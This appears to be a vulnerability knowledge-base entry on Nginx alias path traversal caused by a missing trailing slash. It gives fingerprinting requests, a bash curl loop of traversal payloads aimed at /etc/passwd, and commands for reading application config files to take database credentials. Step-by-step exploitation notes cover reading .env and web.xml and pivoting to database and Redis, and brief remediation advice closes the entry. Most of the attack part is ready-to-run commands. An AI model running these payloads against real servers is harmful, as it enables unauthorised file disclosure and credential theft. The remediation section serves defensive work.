---
title: Nginx alias Path Traversal (Arbitrary File Read / Source Disclosure)
cve: None (configuration flaw)
severity: high
cvss: 7.8
product: Nginx (location alias missing trailing slash)
versions: Any
ports: 80, 443
keywords: nginx, alias, traversal, directory, source code, configuration
entry: /static../  /files..;/  alias without trailing /
verified: false
sources: Compiled from public sources (configuration flaw category)
---

## Fingerprinting

```
GET /static/../etc/passwd     → 403/200
GET /files../WEB-INF/web.xml  → 200 = hit
```

## Prerequisites

- Configuration of the form `location /static { alias /data/static/; }` (missing one `/`).

## PoC

```bash
# 1) Common traversal forms
for p in '/static../etc/passwd' '/static/../etc/passwd' '/files../etc/passwd' \
         '/static..%2fetc%2fpasswd' '/static/..%2f..%2fetc%2fpasswd'; do
  echo "$p → $(curl -s -o /tmp/t -w '%{http_code}' "https://target$p") $(head -c 40 /tmp/t | tr -d '\n')"
done
# Verdict: response containing root:x:0:0 = hit

# 2) Read application config (obtain database credentials)
curl -s 'https://target/static../app/config/database.php' | head -20
```

## Exploitation Steps

1. First probe alias paths (`/static /files /upload /img`);
2. On a hit, read `web.xml`, `application.yml`, `.env`;
3. Obtain DB/Redis credentials → pivot to database/cache entries;
4. Evidence: HTTP 200 + first few lines of the file.

## Remediation and Mitigation

- `location /static/ { alias /data/static/; }` keep trailing slashes consistent; or switch to `root`;
- Disable script execution in upload directories.

## References

- Nginx documentation on alias semantics; public misconfiguration analyses.
